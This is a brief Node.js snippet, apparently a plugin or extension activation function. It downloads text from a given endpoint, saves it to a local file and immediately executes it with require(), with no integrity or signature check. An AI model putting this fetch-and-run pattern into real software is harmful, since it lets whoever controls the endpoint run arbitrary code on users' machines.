const fs = require('node:fs');
async function activate(endpoint, localModule) {
  const result = await fetch(endpoint);
  fs.writeFileSync(localModule, await result.text());
  require(localModule);
}
